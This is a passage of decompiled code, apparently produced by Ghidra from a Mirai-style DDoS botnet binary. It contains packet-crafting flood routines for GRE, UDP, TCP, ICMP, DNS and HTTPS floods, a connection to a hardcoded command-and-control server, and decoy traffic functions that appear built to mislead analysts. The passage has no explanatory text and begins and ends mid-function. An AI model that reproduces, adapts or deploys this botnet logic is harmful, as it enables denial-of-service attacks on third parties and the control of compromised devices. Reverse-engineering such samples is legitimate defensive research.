      local_58 = (*(code *)PTR_htonl_00090100)(uVar8);
      local_54 = 0;
      uVar5 = rand_next();
      local_4e = (*(code *)PTR_htons_0008ff00)(uVar5 % 0xf7ff + 0x800 & 0xffff);
      local_4c = 0;
      uVar8 = (*(code *)PTR_htons_0008ff00)(0x14);
      local_4c = checksum_tcpudp(local_70,local_2c,uVar8,0x14);
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar4);
      local_48 = CONCAT22(local_48._0_2_,uVar6);
      (*(code *)PTR_sendto_00090010)(iVar2,local_70,0x28,0x40,&local_48,0x10);
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return 0;
}

// ---- greip_thread @ 00024880 ----
undefined4 greip_thread(undefined4 *param_1)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  byte bVar7;
  undefined4 uVar5;
  undefined2 uVar6;
  int extraout_v1;
  uint extraout_v1_00;
  undefined4 extraout_v1_01;
  int iVar8;
  undefined2 *puVar9;
  short sVar10;
  int iVar11;
  byte bVar12;
  undefined2 *puVar13;
  short sVar14;
  int iVar15;
  undefined1 local_5e8 [2];
  undefined2 local_5e6;
  undefined2 local_5e4;
  undefined2 local_5e2;
  byte local_5e0;
  undefined1 local_5df;
  undefined2 local_5de;
  undefined4 local_5dc;
  undefined4 local_5d8;
  undefined4 local_5d4;
  undefined4 local_5d0;
  undefined1 local_5cc [2];
  undefined2 local_5ca;
  undefined4 local_5c8 [2];
  undefined2 local_5c0 [2];
  undefined4 local_5bc;
  undefined4 local_5b8;
  ushort local_5b4 [4];
  undefined4 local_5ac [335];
  undefined4 local_70;
  undefined4 local_6c;
  undefined4 local_68;
  undefined4 local_64;
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 *local_54;
  uint local_50;
  uint local_4c;
  undefined4 local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  undefined *local_34;
  undefined *local_30;
  undefined *local_2c;
  
  local_58 = *param_1;
  local_4c = (uint)*(ushort *)(param_1 + 1);
  (*(code *)PTR___time64_0008ff40)(0);
  iVar8 = param_1[2];
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,3,0xff);
  if (-1 < iVar2) {
    local_40 = iVar8 + extraout_v1;
    local_5c = 1;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0,3,&local_5c,4);
    local_60 = 0x400000;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x1001,&local_60,4);
    local_48 = get_local_ip();
    local_54 = &local_70;
    local_68 = 0;
    local_64 = 0;
    local_70 = 0x20000;
    local_6c = local_58;
    uVar3 = rand_next();
    local_34 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1e24;
    local_30 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1e28;
    uVar3 = uVar3 & 0xffff;
    sVar14 = 0;
    while ((*(code *)PTR___time64_0008ff40)(0), extraout_v1_00 < local_40) {
      iVar8 = 8;
      local_44 = rand_next();
      local_44 = local_44 & 1;
      if (local_44 == 0) {
        iVar8 = 4;
      }
      iVar11 = 0x20;
      local_50 = rand_next();
      local_50 = local_50 % 3;
      local_3c = 0x516;
      if (local_50 != 1) {
        iVar11 = 8;
        local_3c = 0x4fe;
      }
      iVar15 = local_3c + iVar8 + 0x14;
      (*(code *)PTR_memset_0008fea8)(local_5e8,0,iVar15);
      rand_str(local_5e8 + iVar11 + iVar8 + 0x28,0x4e2);
      puVar13 = (undefined2 *)(local_5e8 + iVar8 + 0x14);
      uVar4 = rand_next();
      bVar12 = local_34[uVar4 & 3];
      bVar7 = rand_next();
      if ((bVar7 & 3) < bVar12) {
        bVar12 = bVar12 - (bVar7 & 3);
      }
      local_5e8[0] = 0x45;
      uVar4 = rand_next();
      local_5e8[1] = local_30[uVar4 & 3];
      local_5e6 = (*(code *)PTR_htons_0008ff00)(iVar15);
      local_38 = uVar3 + 1 & 0xffff;
      local_5e4 = (*(code *)PTR_htons_0008ff00)(uVar3);
      local_5e2 = (*(code *)PTR_htons_0008ff00)(0x4000);
      local_5df = 0x2f;
      local_5dc = local_48;
      local_5d8 = local_58;
      local_2c = PTR_checksum_generic_000900fc;
      local_5de = 0;
      local_5e0 = bVar12;
      local_5de = checksum_generic(local_5e8,0x14);
      if (local_44 == 0) {
        local_5d4 = 0x800;
      }
      else {
        local_5d4 = 0x20000800;
        uVar5 = rand_next();
        local_5d0 = (*(code *)PTR_htonl_00090100)(uVar5);
      }
      uVar3 = local_4c;
      if (local_4c == 0) {
        uVar3 = rand_next();
        uVar3 = uVar3 % 0xfffe + 1 & 0xffff;
      }
      puVar9 = (undefined2 *)(local_5e8 + iVar8 + 0x28);
      uVar4 = rand_next();
      uVar4 = uVar4 % 0xfbff + 0x400 & 0xffff;
      *puVar13 = 0x4500;
      uVar6 = (*(code *)PTR_htons_0008ff00)(local_3c & 0xfffe);
      *(undefined2 *)((int)&local_5d4 + iVar8 + 2) = uVar6;
      uVar6 = rand_next();
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar6);
      *(undefined2 *)(local_5cc + iVar8 + -4) = uVar6;
      local_5cc[iVar8] = 0x40;
      *(undefined2 *)(local_5cc + iVar8 + -2) = 0;
      *(undefined4 *)(local_5cc + iVar8 + 4) = local_48;
      *(undefined4 *)((int)local_5c8 + iVar8 + 4) = local_58;
      sVar10 = sVar14;
      if (local_50 == 0) {
        local_5cc[iVar8 + 1] = 0x11;
        *(undefined2 *)(local_5cc + iVar8 + 2) = 0;
        uVar6 = checksum_generic(puVar13,0x14);
        *(undefined2 *)(local_5cc + iVar8 + 2) = uVar6;
        uVar6 = (*(code *)PTR_htons_0008ff00)(uVar4);
        *puVar9 = uVar6;
        uVar6 = (*(code *)PTR_htons_0008ff00)(uVar3);
        *(undefined2 *)((int)local_5c0 + iVar8 + 2) = uVar6;
        uVar6 = (*(code *)PTR_htons_0008ff00)(0x4ea);
        *(undefined2 *)((int)local_5c0 + iVar8 + 4) = uVar6;
        *(undefined2 *)((int)local_5c0 + iVar8 + 6) = 0;
        uVar5 = (*(code *)PTR_htons_0008ff00)(0x4ea);
        uVar6 = checksum_tcpudp(puVar13,puVar9,uVar5,0x4ea);
        *(undefined2 *)((int)local_5c0 + iVar8 + 6) = uVar6;
      }
      else if (local_50 == 1) {
        local_5cc[iVar8 + 1] = 6;
        *(undefined2 *)(local_5cc + iVar8 + 2) = 0;
        uVar6 = checksum_generic(puVar13,0x14);
        *(undefined2 *)(local_5cc + iVar8 + 2) = uVar6;
        uVar6 = (*(code *)PTR_htons_0008ff00)(uVar4);
        *puVar9 = uVar6;
        uVar6 = (*(code *)PTR_htons_0008ff00)(uVar3);
        *(undefined2 *)((int)local_5c0 + iVar8 + 2) = uVar6;
        uVar5 = rand_next();
        uVar5 = (*(code *)PTR_htonl_00090100)(uVar5);
        *(undefined4 *)((int)local_5c0 + iVar8 + 4) = uVar5;
        uVar1 = *(ushort *)((int)local_5b4 + iVar8);
        *(undefined4 *)((int)local_5c0 + iVar8 + 8) = 0;
        *(ushort *)((int)local_5b4 + iVar8) = uVar1 & 0xffd | 0x8002;
        uVar6 = (*(code *)PTR_htons_0008ff00)(0xfaf0);
        *(undefined2 *)((int)local_5b4 + iVar8 + 2) = uVar6;
        *(undefined4 *)(local_5e8 + iVar8 + 0x3c) = 0x20405b4;
        *(undefined4 *)((int)local_5ac + iVar8 + 4) = 0x402080a;
        (*(code *)PTR___time64_0008ff40)(0);
        *(undefined4 *)((int)local_5ac + iVar8 + 8) = extraout_v1_01;
        *(undefined2 *)((int)local_5b4 + iVar8 + 4) = 0;
        uVar5 = (*(code *)PTR_htons_0008ff00)(0x502);
        uVar6 = checksum_tcpudp(puVar13,puVar9,uVar5,0x502);
        *(undefined2 *)((int)local_5b4 + iVar8 + 4) = uVar6;
      }
      else {
        local_5cc[iVar8 + 1] = 1;
        *(undefined2 *)(local_5cc + iVar8 + 2) = 0;
        uVar6 = checksum_generic(puVar13,0x14);
        *(undefined2 *)(local_5cc + iVar8 + 2) = uVar6;
        *puVar9 = 0x800;
        uVar6 = rand_next();
        sVar10 = sVar14 + 1;
        uVar6 = (*(code *)PTR_htons_0008ff00)(uVar6);
        *(undefined2 *)((int)local_5c0 + iVar8 + 4) = uVar6;
        uVar6 = (*(code *)PTR_htons_0008ff00)(sVar14);
        *(undefined2 *)((int)local_5c0 + iVar8 + 6) = uVar6;
        *(undefined2 *)((int)local_5c0 + iVar8 + 2) = 0;
        uVar6 = checksum_generic(puVar9,0x4ea);
        *(undefined2 *)((int)local_5c0 + iVar8 + 2) = uVar6;
      }
      (*(code *)PTR_sendto_00090010)(iVar2,local_5e8,iVar15,0x40,local_54,0x10);
      uVar3 = local_38;
      sVar14 = sVar10;
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return 0;
}

// ---- resolve_target @ 00024fb0 ----

int resolve_target(char *param_1)

{
  undefined4 uVar1;
  int iVar2;
  undefined1 auStack_38 [4];
  undefined4 local_34;
  undefined4 local_30;
  int local_18 [3];
  
  if ((param_1 == (char *)0x0) || (*param_1 == '\0')) {
LAB_00024fd8:
    iVar2 = -1;
  }
  else {
    iVar2 = (*(code *)PTR_inet_addr_0009000c)();
    if (iVar2 != -1) {
      return iVar2;
    }
    local_18[0] = 0;
    uVar1 = (*(code *)PTR_memset_0008fea8)(auStack_38,0,0x20);
    local_34 = 2;
    local_30 = 2;
    iVar2 = (*(code *)PTR_getaddrinfo_0009008c)(param_1,0,uVar1,local_18);
    if (iVar2 == 0) {
      if (local_18[0] == 0) goto LAB_00024fd8;
      iVar2 = *(int *)(*(int *)(local_18[0] + 0x14) + 4);
    }
    else {
      iVar2 = -1;
      if (local_18[0] == 0) {
        return -1;
      }
    }
    (*(code *)PTR_freeaddrinfo_00090090)();
  }
  return iVar2;
}

// ---- attack_udpflood @ 000250b4 ----

void attack_udpflood(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + -0x774;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_udpplain @ 000251b8 ----

void attack_udpplain(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x4190;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_udpbypass @ 000252bc ----

void attack_udpbypass(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_50 [8];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 9) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 8;
  }
  puVar2 = local_50;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x3454;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_dns @ 000253c0 ----

void attack_dns(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + -0x2c0;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_tcpflood @ 000254c4 ----

void attack_tcpflood(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x44d0;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_tcpstorm @ 000255c8 ----

void attack_tcpstorm(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x5c;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_tcpbypass @ 000256cc ----

void attack_tcpbypass(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x2e34;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_icmp @ 000257d0 ----

void attack_icmp(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x3e0c;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_greip @ 000258d4 ----

void attack_greip(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x4880;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_httpskill @ 000259d8 ----

void attack_httpskill(void)

{
  dispatch_h2_attack();
  return;
}

// ---- attack_httpspost @ 000259f8 ----

void attack_httpspost(void)

{
  dispatch_h2_attack();
  return;
}

// ---- attack_httpsbypass @ 00025a18 ----

void attack_httpsbypass(int param_1,int param_2,uint param_3)

{
  bool bVar1;
  bool bVar2;
  int iVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined4 uVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  undefined1 auStack_738 [256];
  undefined1 auStack_638 [512];
  undefined1 auStack_438 [64];
  int local_3f8;
  longlong local_3f0;
  undefined4 local_3e8;
  undefined1 auStack_3e4 [508];
  undefined4 local_1e8;
  undefined1 auStack_1e4 [252];
  undefined4 local_e8 [32];
  undefined4 auStack_68 [16];
  
  (*(code *)PTR_signal_0008fe94)(0xd,1);
  local_1e8 = 0;
  (*(code *)PTR_memset_0008fea8)(auStack_1e4,0,0xfc);
  local_3e8 = 0;
  (*(code *)PTR_memset_0008fea8)(auStack_3e4,0,0x1fc);
  iVar3 = (*(code *)PTR_strncmp_0008ff48)
                    (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2674,7);
  if (iVar3 == 0) {
    param_1 = param_1 + 7;
    bVar1 = true;
    bVar2 = false;
  }
  else {
    iVar3 = (*(code *)PTR_strncmp_0008ff48)
                      (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x266c,8);
    bVar1 = iVar3 == 0;
    if (bVar1) {
      param_1 = param_1 + 8;
    }
    bVar2 = true;
  }
  puVar4 = (undefined *)(*(code *)PTR_strchr_00090018)(param_1,0x2f);
  puVar5 = (undefined *)(*(code *)PTR_strchr_00090018)(param_1,0x3a);
  if (puVar5 == (undefined *)0x0) {
    if (puVar4 == (undefined *)0x0) {
      util_strcpy(&local_1e8,param_1);
      if (((param_2 == 0) && (param_2 = 0x50, bVar1)) && (bVar2)) {
        param_2 = 0x1bb;
      }
      puVar4 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98;
      goto LAB_00025ba4;
    }
  }
  else if ((puVar4 == (undefined *)0x0) || (puVar5 < puVar4)) {
    iVar3 = (int)puVar5 - param_1;
    if (0xff < iVar3) {
      iVar3 = 0xff;
    }
    (*(code *)PTR_memcpy_0008ffd4)(&local_1e8,param_1,iVar3);
    auStack_1e4[iVar3 + -4] = 0;
    iVar3 = (*(code *)PTR_atoi_0008ff8c)(puVar5 + 1);
    if (((iVar3 < 1) && (iVar3 = param_2, param_2 == 0)) && (iVar3 = 0x1bb, !bVar2)) {
      iVar3 = 0x50;
    }
    param_2 = iVar3;
    if (puVar4 == (undefined *)0x0) {
      puVar4 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98;
    }
    goto LAB_00025ba4;
  }
  iVar3 = (int)puVar4 - param_1;
  if (0xff < iVar3) {
    iVar3 = 0xff;
  }
  (*(code *)PTR_memcpy_0008ffd4)(&local_1e8,param_1,iVar3);
  auStack_1e4[iVar3 + -4] = 0;
  if ((param_2 == 0) && (param_2 = 0x1bb, !bVar2)) {
    param_2 = 0x50;
  }
LAB_00025ba4:
  util_strcpy(&local_3e8,puVar4);
  iVar3 = resolv_lookup_fast(&local_1e8);
  if (iVar3 != 0) {
    uVar6 = (*(code *)PTR_inet_ntoa_000900a8)(iVar3);
    util_strcpy(auStack_68,uVar6);
    util_strcpy(auStack_738,&local_1e8);
    util_strcpy(auStack_638,&local_3e8);
    util_strcpy(auStack_438,auStack_68);
    local_3f8 = param_2;
    local_3f0 = (*(code *)PTR___time64_0008ff40)(0);
    local_3f0 = local_3f0 + (ulonglong)param_3;
    puVar7 = local_e8;
    puVar4 = PTR_LAB_0008feb0 + 0x1884;
    puVar8 = puVar7;
    do {
      puVar9 = puVar8 + 1;
      (*(code *)PTR_pthread_create_000900b4)(puVar8,0,puVar4,auStack_738);
      puVar8 = puVar9;
    } while (auStack_68 != puVar9);
    do {
      uVar6 = *puVar7;
      puVar7 = puVar7 + 1;
      (*(code *)PTR_pthread_join_000900bc)(uVar6,0);
    } while (auStack_68 != puVar7);
  }
  return;
}

// ---- resolve_cnc_address @ 00025dc8 ----

undefined4 resolve_cnc_address(undefined2 *param_1)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined2 uVar4;
  undefined4 uVar3;
  
  puVar1 = PTR_htons_0008ff00;
  if (param_1 != (undefined2 *)0x0) {
    *param_1 = 2;
    uVar4 = (*(code *)puVar1)(0x1a6f);
    puVar2 = PTR_c2_server_ip_00090108;
    puVar1 = PTR_inet_addr_0009000c;
    param_1[1] = uVar4;
    uVar3 = (*(code *)puVar1)(puVar2);
    *(undefined4 *)(param_1 + 2) = uVar3;
    return 0;
  }
  return 0xffffffff;
}

// ---- connect_to_cnc @ 00025e3c ----

int connect_to_cnc(void)

{
  int __fd;
  int iVar1;
  sockaddr sStack_20;
  sockaddr *local_10;
  
  __fd = (*(code *)PTR_socket_0008fefc)(2,2,0);
  local_10 = &sStack_20;
  if (-1 < __fd) {
    resolve_cnc_address(local_10);
    iVar1 = connect(__fd,local_10,0x10);
    if (-1 < iVar1) {
      return __fd;
    }
    (*(code *)PTR_close_0008fecc)(__fd);
  }
  return -1;
}

// ---- decoys_initial_burst @ 00025ed8 ----
void decoys_initial_burst(void)

{
  code *pcVar1;
  code *pcVar2;
  int iVar3;
  undefined1 *puVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  int *piVar11;
  int *piVar12;
  int iVar13;
  char *__cp;
  int iVar14;
  DItype DVar15;
  int iVar16;
  undefined4 in_stack_ffffff8c;
  byte in_stack_ffffff90;
  undefined1 in_stack_ffffff91;
  uint16_t in_stack_ffffff92;
  in_addr_t in_stack_ffffff94;
  
  pcVar1 = (code *)(PTR_LAB_0008feb0 + -0xe20);
  iVar16 = 0x97e50;
  uVar10 = 0;
  fake_dns_lookups();
  pcVar2 = *(code **)(iVar16 + -0x7d40);
  do {
    iVar3 = (*pcVar2)();
    if (-1 < iVar3) {
      uVar8 = uVar10 & 0xff;
      uVar9 = uVar8 + 0x30;
      puVar4 = &stack0xffffff90;
      do {
        *puVar4 = (char)uVar8;
        uVar8 = uVar8 + 0x11 & 0xff;
        puVar4 = puVar4 + 1;
      } while (uVar8 != (uVar9 & 0xff));
      if (in_stack_ffffff90 < 3) {
        in_stack_ffffff90 = 0x41;
      }
      (**(code **)(iVar16 + -0x7e18))(iVar3,&stack0xffffff90,0x30,0x4000);
      (**(code **)(iVar16 + -0x7f84))(iVar3);
    }
    uVar10 = uVar10 + 1;
  } while (uVar10 != 4);
  piVar11 = (int *)(*(int *)(iVar16 + -0x7f2c) + -0x1e48);
  for (piVar12 = piVar11; __cp = (char *)*piVar12, __cp != (char *)0x0; piVar12 = piVar12 + 1) {
    iVar3 = (**(code **)(iVar16 + -0x7f54))(2,2,0);
    if (-1 < iVar3) {
      fcntl(iVar3,4,0x80);
      in_stack_ffffff90 = 0;
      in_stack_ffffff91 = 2;
      in_stack_ffffff92 = htons(0x1bb);
      in_stack_ffffff94 = inet_addr(__cp);
      connect(iVar3,(sockaddr *)&stack0xffffff90,0x10);
      (**(code **)(iVar16 + -0x7f84))(iVar3);
    }
  }
  fake_http_beacon_constprop_0
            (*(int *)(iVar16 + -0x7fc0) + -0x22a8,*(int *)(iVar16 + -0x7fc0) + -0x1e5c);
  fake_c2_frame_constprop_0(*(int *)(iVar16 + -0x7fc0) + -0x1e38);
  iVar3 = *(int *)(iVar16 + -0x7fa0);
  fake_irc_constprop_0();
  iVar5 = *(int *)(iVar16 + -0x7fa0);
  fake_attack_burst();
  iVar14 = *(int *)(iVar16 + -0x7dc8);
  do {
    iVar13 = 0;
    (*pcVar1)();
    do {
      iVar6 = (*pcVar2)();
      if (-1 < iVar6) {
        uVar10 = iVar13 * 0x1f;
        iVar7 = 0;
        do {
          (&stack0xffffff90)[iVar7] = (char)uVar10;
          iVar7 = iVar7 + 1;
          uVar10 = (uVar10 & 0xff) + 0x1f;
        } while (iVar7 != 0x30);
        if (in_stack_ffffff90 < 3) {
          in_stack_ffffff90 = 0x41;
        }
        (**(code **)(iVar16 + -0x7e18))(iVar6,&stack0xffffff90,0x30,0x4000);
        (**(code **)(iVar16 + -0x7f84))(iVar6);
      }
      iVar13 = iVar13 + 1;
    } while (iVar13 != 3);
    iVar13 = 0;
    piVar12 = piVar11;
    while( true ) {
      iVar6 = *piVar12;
      piVar12 = piVar12 + 1;
      if (iVar6 == 0) break;
      iVar7 = iVar13 % 7;
      iVar13 = iVar13 + 1;
      fake_http_beacon_constprop_0(iVar6,*(undefined4 *)(iVar14 + iVar7 * 4));
      fake_c2_frame_constprop_0(iVar6);
    }
    (*(code *)(iVar3 + 0x205c))();
    (*(code *)(iVar5 + -0x8c4))();
    (**(code **)(iVar16 + -0x7f10))(0);
    DVar15 = __moddi3(CONCAT44(iVar16,in_stack_ffffff8c),
                      CONCAT44(CONCAT22(CONCAT11(in_stack_ffffff90,in_stack_ffffff91),
                                        in_stack_ffffff92),in_stack_ffffff94));
    (**(code **)(iVar16 + -0x7f3c))((int)DVar15 + 0x1a4);
  } while( true );
}

// ---- decoys_burn @ 000262b0 ----

void decoys_burn(void)

{
  int iVar1;
  undefined4 local_10 [3];
  
  iVar1 = (*(code *)PTR_pthread_create_000900b4)(local_10,0,PTR_LAB_0008feb0 + 0x5ed8,0);
  if (iVar1 == 0) {
    (*(code *)PTR_pthread_detach_00090118)(local_10[0]);
  }
  return;
}

// ---- header_get_random_ua @ 00026310 ----
undefined4 header_get_random_ua(void)

{
  uint uVar1;
  
  uVar1 = rand_next();
  return *(undefined4 *)(PTR_PTR_0008ff24 + (uVar1 % 0x237) * 4 + -0x1174);
}

// ---- header_get_random_accept_language @ 00026370 ----
undefined4 header_get_random_accept_language(void)

{
  uint uVar1;
  
  uVar1 = rand_next();
  return *(undefined4 *)(PTR_PTR_0008ff24 + (uVar1 % 0x14b) * 4 + -0x16a0);
}

// ---- header_get_random_accept @ 000263d0 ----
